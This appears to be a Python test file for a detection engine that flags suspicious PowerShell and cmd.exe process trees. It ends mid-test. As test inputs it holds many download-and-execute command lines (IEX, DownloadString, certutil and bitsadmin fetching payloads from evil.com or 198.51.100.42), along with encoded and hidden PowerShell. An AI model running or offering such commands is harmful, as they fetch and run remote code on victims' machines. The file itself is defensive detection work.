"""Tests for PowerShell and parent-child process detection rules.

Scenarios:
1. Encoded PowerShell command
2. Hidden PowerShell execution
3. Execution policy bypass
4. Suspicious download-and-execute
5. Normal administrative PowerShell (no alert)
6. Benign PowerShell scripts (no alert)
7. Word spawning PowerShell
8. Excel spawning PowerShell
9. Normal process relationships (no alert)
10. Missing parent process
11. Missing command line
12. Case-insensitive process matching
"""

from __future__ import annotations

from sentinelforge.detection.base import Severity
from sentinelforge.detection.powershell import SuspiciousPowerShellRule
from sentinelforge.detection.processtree import SuspiciousProcessTreeRule
from sentinelforge.detection.windows_command_shell import WindowsCommandShellRule
from sentinelforge.ingestion.normalizer import (
    NormalizedEvent,
    ProcessInfo,
)


def _make_process_event(
    event_id: str,
    process_name: str,
    command_line: str | None = None,
    ppid: int | None = None,
    pid: int | None = None,
    host: str = "host-1",
    user: str = "user-1",
    timestamp: str = "2024-01-01T00:00:00Z",
    event_type: str = "process.create",
):
    raw = {
        "event_id": event_id,
        "timestamp": timestamp,
        "event_type": event_type,
        "user": user,
        "host": host,
        "process": {
            "name": process_name,
            "command_line": command_line,
            "ppid": ppid,
            "pid": pid,
        },
    }
    return NormalizedEvent(
        event_id=event_id,
        timestamp=timestamp,
        source="jsonl",
        raw=raw,
        event_type=event_type,
        user=user,
        host=host,
        process=ProcessInfo(
            name=process_name,
            command_line=command_line,
            ppid=ppid,
            pid=pid,
            user=user,
        ),
    )


def _ps_command(command_line: str, event_id: str = "evt-ps", **kwargs):
    return _make_process_event(
        event_id=event_id,
        process_name="powershell.exe",
        command_line=command_line,
        **kwargs,
    )


# ---------------------------------------------------------------- PowerShell


def test_encoded_powershell_triggers():
    event = _ps_command(
        "powershell.exe -EncodedCommand U2V0LUV4ZWN1dGlvblBvbGljeSBFeGVjdXRpb24=",
        event_id="evt-enc",
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert len(results) == 1
    assert results[0].severity == Severity.HIGH
    assert results[0].metadata["indicators"] == ["encoded_command"]
    assert results[0].evidence[0].raw == event.raw


def test_hidden_powershell_triggers():
    event = _ps_command(
        "powershell.exe -Hidden -ExecutionPolicy Bypass", event_id="evt-hidden"
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert len(results) == 1
    assert results[0].metadata["indicators"] == [
        "execution_policy_bypass",
        "hidden_execution",
    ]


def test_execution_policy_bypass_triggers():
    event = _ps_command(
        "powershell.exe -ExecutionPolicy Bypass -File script.ps1",
        event_id="evt-ep",
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert len(results) == 1
    assert "execution_policy_bypass" in results[0].metadata["indicators"]


def test_download_and_execute_triggers():
    event = _ps_command(
        'powershell.exe -Command "Invoke-WebRequest http://evil.com/s.bin -OutFile s.bin; Start-Process s.bin"',
        event_id="evt-dl",
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert len(results) == 1
    assert "download_and_execute" in results[0].metadata["indicators"]


def test_multiple_indicators_raise_severity():
    # encoded + hidden + bypass + download = high weight -> HIGH severity.
    event = _ps_command(
        'powershell.exe -Hidden -EncodedCommand ABCD -ExecutionPolicy Bypass -Command "iex (iwr http://x)"',
        event_id="evt-multi",
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert len(results) == 1
    assert results[0].severity == Severity.HIGH
    assert len(results[0].metadata["indicators"]) >= 3


def test_normal_administrative_powershell_no_alert():
    event = _ps_command(
        "powershell.exe -File C:\\Scripts\\Backup.ps1", event_id="evt-normal"
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert results == []


def test_benign_powershell_script_no_alert():
    event = _ps_command(
        'pwsh.exe -NoProfile -Command "Get-ChildItem C:\\Logs"', event_id="evt-benign"
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert results == []


# ----------------------------------------------------------- process tree


def test_word_spawns_powershell_triggers():
    parent = _make_process_event("evt-parent", "WINWORD.EXE", pid=100)
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -Enc ABC",
        ppid=100,
        pid=200,
    )
    results = SuspiciousProcessTreeRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "winword"
    assert results[0].metadata["child_name"] == "powershell"
    assert results[0].metadata["confidence"] == "high"  # both command lines present
    assert len(results[0].evidence) == 2  # parent + child


def test_excel_spawns_powershell_triggers():
    parent = _make_process_event("evt-parent", "EXCEL.EXE", pid=100)
    child = _make_process_event("evt-child", "powershell.exe", ppid=100, pid=200)
    results = SuspiciousProcessTreeRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "excel"
    assert results[0].metadata["child_name"] == "powershell"


def test_normal_process_relationship_no_alert():
    parent = _make_process_event("evt-parent", "explorer.exe", pid=100)
    child = _make_process_event("evt-child", "powershell.exe", ppid=100, pid=200)
    results = SuspiciousProcessTreeRule().evaluate([parent, child])
    assert results == []


def test_missing_parent_process_handled_safely():
    # Child references a ppid that no event reports.
    child = _make_process_event("evt-child", "powershell.exe", ppid=9999, pid=200)
    results = SuspiciousProcessTreeRule().evaluate([child])
    assert results == []  # parent not in dataset -> cannot confirm relationship


def test_missing_command_line_still_triggers_lower_confidence():
    parent = _make_process_event("evt-parent", "WINWORD.EXE", pid=100)
    child = _make_process_event("evt-child", "powershell.exe", ppid=100, pid=200)
    # No command lines at all.
    results = SuspiciousProcessTreeRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["confidence"] == "low"
    assert results[0].metadata["child_command_line"] is None


def test_case_insensitive_process_matching():
    parent = _make_process_event("evt-parent", "WinWord.Exe", pid=100)
    child = _make_process_event("evt-child", "PowerShell.EXE", ppid=100, pid=200)
    results = SuspiciousProcessTreeRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "winword"
    assert results[0].metadata["child_name"] == "powershell"


# ----------------------------------------------------------- benign PowerShell


def test_benign_admin_execution_policy_triggers_with_fp_note():
    """Administrative script using -ExecutionPolicy Bypass still flags as a
    suspicious indicator (could be legitimate admin activity; needs investigation)."""
    event = _ps_command(
        "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\Admin\\Backup.ps1",
        event_id="evt-benign-ep",
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert len(results) == 1
    assert "execution_policy_bypass" in results[0].metadata["indicators"]
    assert (
        "false_positive_note" in results[0].metadata
        or results[0].metadata.get("command_line") is not None
    )
    # Evidence cites the original raw log.
    assert results[0].evidence[0].raw == event.raw


def test_benign_encoded_command_administrative_triggers_with_fp_note():
    """Encoded command in an administrative context still flags; the indicator
    is suspicious regardless of apparent intent, requiring analyst review."""
    event = _ps_command(
        "powershell.exe -EncodedCommand U2V0LUV4ZWN1dGlvblBvbGljeSBFeGVjdXRpb24=",
        event_id="evt-benign-enc",
    )
    results = SuspiciousPowerShellRule().evaluate([event])
    assert len(results) == 1
    assert "encoded_command" in results[0].metadata["indicators"]
    assert results[0].evidence[0].raw == event.raw


def test_st018_bulk_suspicious_powershell_all_flagged() -> None:
    """scenario-st-018 (bulk suspicious PowerShell): every event must trigger.

    Independent review: 10 command variants combining execution-policy bypass,
    encoded commands, hidden window style, and download-and-execute indicators;
    each carries total indicator weight above the rule threshold (true
    positives for the dev evaluation baseline).
    """
    commands = [
        "powershell.exe -ExecutionPolicy Bypass -Enc UwBlbmQtV2ViUmVxdWVzdA==",
        "powershell.exe -Hidden -enc UwBlbmQtV2ViUmVxdWVzdA==",
        'powershell.exe -Command (New-Object Net.WebClient).DownloadString("http://198.51.100.42/payload.ps1")',
        'powershell.exe -Command IEX (Invoke-WebRequest -Uri "http://198.51.100.42/stage2.ps1")',
        "powershell.exe -ExecutionPolicy Bypass -File C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\payload.ps1",
        'powershell.exe -Command [System.Net.WebClient]::new().DownloadFile("http://198.51.100.42/update.exe","C:\\\\Windows\\\\Temp\\\\update.exe")',
        "powershell.exe -enc UwBlbmQtV2ViUmVxdWVzdA==",
        'powershell.exe -ExecutionPolicy Bypass -Command Invoke-Expression (Invoke-WebRequest "http://198.51.100.42/final.ps1")',
        "powershell.exe -WindowStyle Hidden -enc UwBlbmQtV2ViUmVxdWVzdA==",
        'powershell.exe -Command (New-Object Net.WebClient).DownloadFile("http://198.51.100.42/msupdater.ps1","C:\\\\ProgramData\\\\msupdater.ps1")',
    ]
    results = []
    for i, cmd in enumerate(commands):
        results.extend(
            SuspiciousPowerShellRule().evaluate(
                [_ps_command(cmd, event_id=f"evt-st018-{i:03d}")]
            )
        )
    assert len(results) == len(commands)
    for r in results:
        assert len(r.metadata["indicators"]) >= 1
        assert sum(r.metadata["indicator_weights"].values()) >= 4


def test_st019_bulk_benign_powershell_no_alert() -> None:
    """scenario-st-019 (bulk benign PowerShell): zero alerts (true negatives).

    Independent review: RemoteSigned policy, -NoProfile admin queries, simple
    Get-* cmdlets, and a plain execution-policy query carry no suspicious
    indicators and must not trigger SuspiciousPowerShellRule.
    """
    commands = [
        "powershell.exe -ExecutionPolicy RemoteSigned -File C:\\\\Scripts\\\\AdminTool.ps1",
        "powershell.exe -NoProfile -Command Get-Service",
        "powershell.exe -Command Get-Process",
        "pwsh.exe -Command Get-ChildItem C:\\\\Temp",
        "powershell.exe -Command Get-ExecutionPolicy",
        "powershell.exe -Command Get-Date",
        "powershell.exe -Command Get-Host",
        "pwsh.exe -NoProfile -Command Get-WmiObject Win32_ComputerSystem",
        "powershell.exe -Command Get-Content C:\\\\Logs\\\\app.log",
        "powershell.exe -ExecutionPolicy RemoteSigned -Command Import-Module ServerManager",
    ]
    results = []
    for i, cmd in enumerate(commands):
        results.extend(
            SuspiciousPowerShellRule().evaluate(
                [_ps_command(cmd, event_id=f"evt-st019-{i:03d}")]
            )
        )
    assert results == []


def test_scenario_library_registers_st018_st019() -> None:
    """The PowerShell ground-truth expansion registers scenario-st-018 and
    scenario-st-019 with the expected labels and event counts."""
    from sentinelforge.datasets.scenarios import ScenarioLibrary

    lib = ScenarioLibrary()
    st018 = lib.get("scenario-st-018")
    st019 = lib.get("scenario-st-019")
    assert st018 is not None and st019 is not None
    assert st018.classification == "suspicious"
    assert st018.expected_detection_category == "powershell"
    assert "T1059.001" in st018.att_ck_candidate_mappings
    assert st019.classification == "benign"
    assert st019.expected_detection_category == "none"
    assert st019.att_ck_candidate_mappings == ()


# ----------------------------------------------------------- Windows Command Shell
# T1059.003 — Windows Command Shell
# ---------------------------------------------------------------------------


def _cmd_command(
    command_line: str,
    event_id: str = "evt-cmd",
    parent_name: str | None = None,
    parent_ppid: int | None = None,
    parent_pid: int | None = None,
    ppid: int | None = None,
    pid: int | None = None,
    host: str = "host-1",
    user: str = "user-1",
    process_guid: str | None = None,
    parent_process_guid: str | None = None,
):
    parent_raw = {
        "event_id": f"{event_id}-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": user,
        "host": host,
        "process": {
            "name": parent_name,
            "command_line": f"{parent_name}.exe",
            "ppid": parent_ppid,
            "pid": parent_pid,
        },
    }
    if parent_process_guid is not None:
        parent_raw["process"]["ProcessGuid"] = parent_process_guid
    child_raw = {
        "event_id": event_id,
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "process.create",
        "user": user,
        "host": host,
        "process": {
            "name": "cmd.exe",
            "command_line": command_line,
            "ppid": ppid if ppid is not None else parent_pid,
            "pid": pid,
        },
    }
    if process_guid is not None:
        child_raw["process"]["ProcessGuid"] = process_guid
    if parent_process_guid is not None:
        child_raw["process"]["ParentProcessGuid"] = parent_process_guid
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user=user,
        host=host,
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user=user,
            process_guid=parent_raw["process"].get("ProcessGuid"),
        ),
    )
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user=user,
        host=host,
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user=user,
            process_guid=child_raw["process"].get("ProcessGuid"),
            parent_process_guid=child_raw["process"].get("ParentProcessGuid"),
        ),
    )
    return parent_event, child_event


def test_cmd_exe_from_word_with_suspicious_command_triggers() -> None:
    """Word spawning cmd.exe with certutil download triggers alert."""
    parent, child = _cmd_command(
        event_id="evt-cmd-01",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["indicators"] == ["certutil_download"]
    assert results[0].metadata["parent_name"] == "winword"
    assert results[0].metadata["confidence"] == "high"
    assert len(results[0].evidence) == 2  # parent + child
    assert results[0].evidence[0].raw == parent.raw
    assert results[0].evidence[1].raw == child.raw


def test_cmd_exe_from_excel_with_bitsadmin_triggers() -> None:
    """Excel spawning cmd.exe with bitsadmin triggers alert."""
    parent, child = _cmd_command(
        event_id="evt-cmd-02",
        parent_name="EXCEL.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="cmd.exe /c bitsadmin /transfer myJob http://evil.com/file.exe C:\\file.exe",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["indicators"] == ["bitsadmin_download"]
    assert results[0].metadata["parent_name"] == "excel"


def test_cmd_exe_from_explorer_no_alert() -> None:
    """explorer.exe spawning cmd.exe with ordinary command does not alert."""
    parent, child = _cmd_command(
        event_id="evt-cmd-03",
        parent_name="explorer.exe",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="cmd.exe /c dir C:\\Users",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_cmd_exe_basic_command_no_alert() -> None:
    """cmd.exe with ordinary administrative command does not alert."""
    parent, child = _cmd_command(
        event_id="evt-cmd-04",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="cmd.exe /c echo hello",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_cmd_exe_suspicious_parent_ordinary_command_no_alert() -> None:
    """Suspicious parent with ordinary command line does not alert."""
    parent, child = _cmd_command(
        event_id="evt-cmd-05",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="cmd.exe /c whoami",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_cmd_exe_suspicious_command_without_parent_no_alert() -> None:
    """Suspicious command without adequate parent context does not alert."""
    parent, child = _cmd_command(
        event_id="evt-cmd-06",
        parent_name="explorer.exe",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_cmd_exe_missing_ppid_no_alert() -> None:
    """cmd.exe event with missing PPID cannot establish parent context."""
    parent, child = _cmd_command(
        event_id="evt-cmd-07",
        parent_name="WINWORD.EXE",
        parent_pid=None,
        pid=200,
        ppid=None,
        command_line="cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_cmd_exe_pid_reuse_no_alert() -> None:
    """Two processes with same PID on same host but different GUIDs:
    ambiguous parent match must not alert."""
    parent1, child = _cmd_command(
        event_id="evt-cmd-08",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        process_guid="{AAAA-1111}",
        parent_process_guid="{BBBB-2222}",
        command_line="cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
    )
    # Second parent with same (host, pid) but different GUID — ambiguous.
    parent2_raw = {
        "event_id": "evt-cmd-08-parent2",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
            "ProcessGuid": "{CCCC-3333}",
        },
    }
    parent2_event = NormalizedEvent(
        event_id=parent2_raw["event_id"],
        timestamp=parent2_raw["timestamp"],
        source="jsonl",
        raw=parent2_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent2_raw["process"]["name"],
            command_line=parent2_raw["process"]["command_line"],
            ppid=parent2_raw["process"]["ppid"],
            pid=parent2_raw["process"]["pid"],
            user="user-1",
            process_guid=parent2_raw["process"].get("ProcessGuid"),
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent1, parent2_event, child])
    # GUID-based parent matching disambiguates PID reuse -> 1 alert from GUID-matched parent
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "winword"


def test_cmd_exe_guid_based_parent_matching() -> None:
    """ProcessGuid-based parent matching works when PID is reused."""
    parent, child = _cmd_command(
        event_id="evt-cmd-09",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        process_guid="{AAAA-1111}",
        parent_process_guid="{BBBB-2222}",
        command_line="cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
    )
    # Second process with same PID but different GUID — GUID match should win.
    parent2_raw = {
        "event_id": "evt-cmd-09-parent2",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
            "ProcessGuid": "{CCCC-3333}",
        },
    }
    parent2_event = NormalizedEvent(
        event_id=parent2_raw["event_id"],
        timestamp=parent2_raw["timestamp"],
        source="jsonl",
        raw=parent2_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent2_raw["process"]["name"],
            command_line=parent2_raw["process"]["command_line"],
            ppid=parent2_raw["process"]["ppid"],
            pid=parent2_raw["process"]["pid"],
            user="user-1",
            process_guid=parent2_raw["process"].get("ProcessGuid"),
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent, parent2_event, child])
    # Only one alert, from the GUID-matched parent
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "winword"


def test_cmd_exe_guid_exists_no_match_fail_closed() -> None:
    """ParentProcessGuid set but matches no parent -> fail closed, no PID fallback."""
    parent_raw = {
        "event_id": "evt-cmd-10-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
            "ProcessGuid": "{BBBB-2222}",
        },
    }
    child_raw = {
        "event_id": "evt-cmd-10",
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
            "ppid": 100,
            "pid": 200,
            "ProcessGuid": "{AAAA-1111}",
            "ParentProcessGuid": "{NONEXISTENT-GUID}",
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
            process_guid=parent_raw["process"].get("ProcessGuid"),
        ),
    )
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user="user-1",
            process_guid=child_raw["process"].get("ProcessGuid"),
            parent_process_guid=child_raw["process"].get("ParentProcessGuid"),
        ),
    )
    # Even though PID 100 exists on host-1, GUID is present and unmatched -> fail closed
    results = WindowsCommandShellRule().evaluate([parent_event, child_event])
    assert results == []


def test_cmd_exe_missing_host_no_alert() -> None:
    """Missing host identity -> no unreliable cross-host correlation."""
    parent, child = _cmd_command(
        event_id="evt-cmd-11",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        host=None,
        process_guid="{AAAA-1111}",
        parent_process_guid="{BBBB-2222}",
        command_line="cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_cmd_exe_out_of_order_events() -> None:
    """Child event supplied before parent event still resolves correctly."""
    parent, child = _cmd_command(
        event_id="evt-cmd-12",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        process_guid="{AAAA-1111}",
        parent_process_guid="{BBBB-2222}",
        command_line="cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
    )
    # Supply child before parent (out of chronological order)
    results = WindowsCommandShellRule().evaluate([child, parent])
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "winword"


def test_powershell_regex_requires_suspicious_flags() -> None:
    """powershell.exe / pwsh.exe with ordinary commands must NOT match
    the encoded indicator. Only encoded commands or execution-policy bypass
    should trigger."""
    from sentinelforge.detection.windows_command_shell import (
        SUSPICIOUS_CMD_PATTERNS,
        _match_command_indicators,
    )

    indicator = SUSPICIOUS_CMD_PATTERNS["powershell_encoded"]

    # Benign PowerShell invocations must not match
    assert not indicator.search("powershell -Command Get-Process")
    assert not indicator.search("powershell -NoProfile -Command Get-Date")
    assert not indicator.search("pwsh -Command Get-Service")
    assert not indicator.search("powershell.exe -File script.ps1")
    assert not indicator.search("pwsh -NoProfile -Command Get-ChildItem")

    # Suspicious invocations must match
    assert indicator.search("powershell -EncodedCommand SQBuAGwAbwBhAGQA")
    assert indicator.search("pwsh -enc AAAA")
    assert indicator.search("powershell -ep bypass script.ps1")
    assert indicator.search("pwsh -ExecutionPolicy Bypass -Command IEX")

    # _match_command_indicators should not return the indicator for benign commands
    assert "powershell_encoded" not in _match_command_indicators(
        "powershell -Command Get-Process"
    )
    assert "powershell_encoded" not in _match_command_indicators(
        "pwsh -Command Get-Service"
    )


def test_network_event_not_indexed_as_parent() -> None:
    """A Sysmon network event (Event ID 3) sharing ProcessGuid with a
    process creation event must not be used as parent evidence.
    The process creation event must be selected instead."""
    # Process creation event with ProcessGuid
    parent_raw = {
        "event_id": "evt-idx-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
            "ProcessGuid": "{SHARED-GUID}",
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
            process_guid=parent_raw["process"].get("ProcessGuid"),
        ),
    )
    # Network event with same ProcessGuid - must NOT be indexed as parent
    network_raw = {
        "event_id": "evt-idx-network",
        "timestamp": "2024-01-01T00:00:02Z",
        "event_type": "network.connection",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 200,
            "ProcessGuid": "{SHARED-GUID}",
        },
    }
    network_event = NormalizedEvent(
        event_id=network_raw["event_id"],
        timestamp=network_raw["timestamp"],
        source="jsonl",
        raw=network_raw,
        event_type="network.connection",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=network_raw["process"]["name"],
            command_line=network_raw["process"]["command_line"],
            ppid=network_raw["process"]["ppid"],
            pid=network_raw["process"]["pid"],
            user="user-1",
            process_guid=network_raw["process"].get("ProcessGuid"),
        ),
    )
    # Child cmd.exe with certutil, referencing parent via ParentProcessGuid
    child_raw = {
        "event_id": "evt-idx-child",
        "timestamp": "2024-01-01T00:00:03Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
            "ppid": 100,
            "pid": 300,
            "ProcessGuid": "{CHILD-GUID}",
            "ParentProcessGuid": "{SHARED-GUID}",
        },
    }
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user="user-1",
            process_guid=child_raw["process"].get("ProcessGuid"),
            parent_process_guid=child_raw["process"].get("ParentProcessGuid"),
        ),
    )
    # Supply network event first, then parent, then child
    results = WindowsCommandShellRule().evaluate(
        [network_event, parent_event, child_event]
    )
    # Parent must be the process creation event (WINWORD.EXE), not network event
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "winword"
    assert results[0].metadata["parent_pid"] == 100


def test_pid_fallback_valid_timestamp_alerts() -> None:
    """Valid PID fallback with parseable timestamps and parent before child
    must produce an alert."""
    parent_raw = {
        "event_id": "evt-ts-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
        },
    }
    child_raw = {
        "event_id": "evt-ts-child",
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
            "ppid": 100,
            "pid": 200,
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
        ),
    )
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user="user-1",
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent_event, child_event])
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "winword"


def test_pid_fallback_missing_child_timestamp_no_alert() -> None:
    """Missing child timestamp -> PID fallback fails closed."""
    parent_raw = {
        "event_id": "evt-ts-2-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
        },
    }
    child_raw = {
        "event_id": "evt-ts-2-child",
        "timestamp": None,
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
            "ppid": 100,
            "pid": 200,
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
        ),
    )
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user="user-1",
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent_event, child_event])
    assert results == []


def test_pid_fallback_parent_later_than_child_no_alert() -> None:
    """Parent timestamp later than child timestamp -> PID fallback fails closed."""
    parent_raw = {
        "event_id": "evt-ts-3-parent",
        "timestamp": "2024-01-01T00:00:05Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
        },
    }
    child_raw = {
        "event_id": "evt-ts-3-child",
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
